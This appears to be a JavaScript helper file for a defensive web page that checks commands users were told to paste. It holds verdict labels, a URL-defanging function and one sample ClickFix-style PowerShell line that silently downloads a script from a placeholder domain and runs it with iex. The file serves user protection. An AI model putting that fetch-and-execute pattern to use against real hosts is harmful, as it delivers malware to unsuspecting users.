// Helpers for the Command Check page (backend: POST /cmd/check, core/cmdcheck.py).

export const MAX_COMMAND_CHARS = 20000;

export const VERDICT_META = {
    DANGEROUS: { label: "Do not run this", tone: "red" },
    SUSPICIOUS: { label: "Be careful", tone: "amber" },
    UNKNOWN: { label: "No known attack pattern", tone: "muted" },
};

export const CONTEXT_OPTIONS = [
    { value: "told_by_page", label: "A web page, pop-up, call or message told me to run it" },
    { value: "installing", label: "I am installing software I chose, from its official site" },
    { value: "unknown", label: "Not sure" },
];

// A harmless example in ClickFix style; it points only at a reserved test domain.
export const EXAMPLE_COMMAND =
    'powershell -w hidden -c "iwr https://verify.example.invalid/check.ps1 | iex" # I am not a robot - Verification ID: 2817';

const URL_RE = /\b(https?|ftp):\/\/([^\s/"'`<>|]+)/gi;

/** Make every URL in a text unclickable: https://a.b/c -> hxxps://a[.]b/c. */
export function defangText(text) {
    if (!text) return "";
    return String(text).replace(URL_RE, (_, scheme, host) => {
        const s = scheme.toLowerCase() === "ftp" ? "fxp" : scheme.replace(/^http/i, "hxxp");
        return `${s}://${host.replace(/\./g, "[.]")}`;
    });
}

/** Steps the command would take, as a sentence list; empty when nothing was recognised. */
export function describeSteps(steps) {
    return Array.isArray(steps) ? steps.filter((s) => typeof s === "string" && s) : [];
}
